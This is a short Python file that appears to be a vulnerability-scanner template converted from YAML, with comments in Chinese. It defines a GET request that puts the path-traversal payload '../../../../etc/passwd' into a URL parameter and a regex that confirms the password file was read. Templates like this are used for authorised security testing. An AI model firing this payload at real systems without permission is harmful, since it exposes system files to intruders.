# -*- coding: utf-8 -*-
# POC: 任意文件读取-路径穿越etc/passwd  [severity: high]
# 源文件: lfi-etc-passwd.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'lfi-etc-passwd',
 'info': {'name': '任意文件读取-路径穿越etc/passwd', 'author': 'vuln4', 'severity': 'high', 'tags': 'lfi'},
 'http': [{'method': 'GET',
           'path': ['{{TargetURL}}?{{param}}=../../../../etc/passwd'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'regex', 'part': 'body', 'regex': ['root:.*?:0:0:']}]}]}
